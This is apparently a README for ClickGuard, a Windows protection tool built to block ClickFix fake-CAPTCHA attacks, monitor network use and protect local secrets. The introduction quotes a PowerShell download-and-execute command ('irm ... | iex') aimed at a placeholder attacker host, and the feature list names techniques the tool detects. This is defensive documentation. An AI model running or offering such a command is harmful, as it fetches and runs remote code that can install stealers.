# ClickGuard

A Windows protection layer that runs **alongside Microsoft Defender** and closes the gaps it
leaves open. It was built after a real **ClickFix / fake-CAPTCHA** attack: a page showing a
fake "Verify you are human" check told the user to press **Win+R** and paste a command like

```
irm 'https://<attacker>/...' | iex
```

which installed an infostealer through a signed runtime (Deno) that antivirus trusted.

ClickGuard stops that chain at every step, cleans up what an infection left behind, watches
which programs send data where, and keeps local secrets (`.env` files, keys, cloud
credentials) out of reach of stealers.

It ships as two programs built from one Rust library:

| Program | What it is |
|---|---|
| `clickguard.exe` | Command-line tool and headless guard (`src/`) |
| `clickguard-app.exe` | Desktop app with a tray icon (Tauri 2 + React, `app/`) |

## Features

| Area | What it does |
|---|---|
| **Clipboard guard** | Swaps a pasted ClickFix command for a harmless warning line (original kept in quarantine) and puts back crypto addresses a clipper replaced. |
| **Process guard** | Checks every new shell and every program started from a user folder; kills download-and-run, hidden network PowerShell, encoded payloads, mshta/rundll32 tricks, the Deno loader and Win+R shells, with their whole process tree. |
| **Running-process scanner** | Scores every running process: rule hits, Windows-name masquerading, unsigned programs in user folders, deleted program files, script hosts, Office-spawned shells. |
| **Network monitor** | Every outbound connection by program, with live domain names (ETW, admin). Flags exfiltration channels, tunnels, Tor/RAT ports and threat-intel matches; one-click firewall block or auto-block. |
| **Credential tripwire** | Audits reads of browser passwords and cookies, Discord/Telegram sessions and crypto wallets; any unexpected reader raises a Critical alert (admin). |
| **Tamper watch** | Proxy/PAC hijack, hosts-file redirects, new root certificates, rogue DNS, Defender exclusions, new services. |
| **Incidents** | Alerts grouped per program into cases with an attack path, MITRE ATT&CK IDs, affected assets, a triage timeline and one-click containment. |
| **Secret Vault** | Finds plaintext secrets, encrypts `.env` files into a local vault (XChaCha20-Poly1305 + DPAPI, optional passphrase or Windows Hello), and injects them at run time with `clickguard run -- <cmd>`. Decoy files and read auditing catch stealers. |
| **Scan & Clean** | Finds and removes infection traces (autoruns, tasks, startup items, Deno loader, history) with a full backup, then runs Defender. |
| **Hardening** | Blocks Win+R, turns on PowerShell script-block logging, starts the guard at login. Every step can be undone. |

## Quick start

```powershell
# Desktop app (development)
pnpm install
pnpm tauri dev

# CLI
cargo build --release
.\target\release\clickguard.exe install-cli   # `clickguard` in every terminal
clickguard scan                                # read-only infection check
clickguard watch                               # run the guard without the app
```

Closing the app window keeps protection running in the tray; use **Quit** in the tray menu to
stop it. Features marked *admin* need **Run as admin** in the top bar.

## Documentation

| Document | For |
|---|---|
| [User guide](docs/USER-GUIDE.md) | Every app page and CLI command, the Secret Vault workflow |
| [Architecture](docs/ARCHITECTURE.md) | How the engine, guard threads, app and storage fit together |
| [Security model](docs/SECURITY.md) | What ClickGuard protects against, how, and its limits |
| [Development](docs/DEVELOPMENT.md) | Building, testing, UI work, themes, conventions, releasing |
| [Roadmap](docs/ROADMAP.md) | Missing features that can be built next, with priority and effort |
| [Changelog](CHANGELOG.md) | What changed in each commit |
| [Handoff](docs/HANDOFF.md) | Full project memory for a new contributor or agent session |

## Limits

ClickGuard is a user-mode guard on top of Defender, not a kernel driver. It does not inspect
encrypted traffic, cannot see rootkits, and polls processes and connections, so a very short
lived one can be missed. Cleaning removes what malware left behind; it cannot undo theft. If a
payload ran, change your passwords from a clean device, sign out all sessions and rotate API keys.
See [Security model](docs/SECURITY.md).
